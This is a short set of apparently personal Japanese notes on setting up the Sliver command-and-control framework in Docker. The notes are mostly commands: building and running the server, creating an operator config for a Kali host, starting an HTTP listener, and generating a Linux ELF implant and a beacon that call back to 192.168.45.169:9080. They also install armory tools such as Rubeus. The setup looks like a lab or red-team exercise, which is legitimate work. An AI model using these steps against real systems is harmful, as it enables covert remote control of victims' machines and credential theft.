公式イメージからとってきてイメージを作る

cd ~
git clone https://github.com/BishopFox/sliver.git
cd sliver
sudo docker build --target production -t sliver .

コンテナで起動
sudo docker run -it --name sliver-server \
  -v sliver-data:/root/.sliver \
  -v ~/sliver-share:/share \
  -p 31337:31337 \
  -p 9080:9080 -p 9443:9443 \
  sliver

マルチプレイヤーを有効

multiplayer

オペレーター（接続用の設定）を作る
new-operator --name kali --lhost 192.168.45.169 --permissions all --save /share/kali.cfg

new-operator --name kali --lhost 192.168.45.169 --permissions all --save /root/kali.cfg

multiplayer
new-operator --name kali --lhost 192.168.45.169 --permissions all

--name kali … オペレーターの名前（好きな名前でOK）
--lhost … クライアントがつなぎに行く先＝Kali のIP
--save /share/kali.cfg … 設定ファイルの保存先。/share はさっき作った ~/sliver-share とつながっているので、Kali 本体側に ~/sliver-share/kali.cfg ができます

つなぐ手順（別ターミナル）
sliver-client import ~/sliver-share/kali_192.168.45.169.cfg

sliver-client

リスナーを立てて、動作を確認
http --lport 9080
jobs

ペイロード作成
generate --http 192.168.45.169:9080 --os linux --arch amd64 --format elf --save /tmp/implant

スリープ及びジッター
generate beacon --http 192.168.45.169:9080 --os linux --arch amd64 --seconds 30 --jitter 10 --save /tmp/beacon

ビーコンの設定
reconfig設定

成功したか確認する方法
becons

--http 192.168.45.169:9080 … エージェントが連絡してくる先（さっき立てたリスナー）
できたファイルは Kali の /tmp/implant に保存されます

確認方法
implants

スリバー　コマンド追加
armory                  # 入れられるツールの一覧を見る
armory install all      # 全部入れる
armory install rubeus   # 個別に入れる
armory update           # 更新する
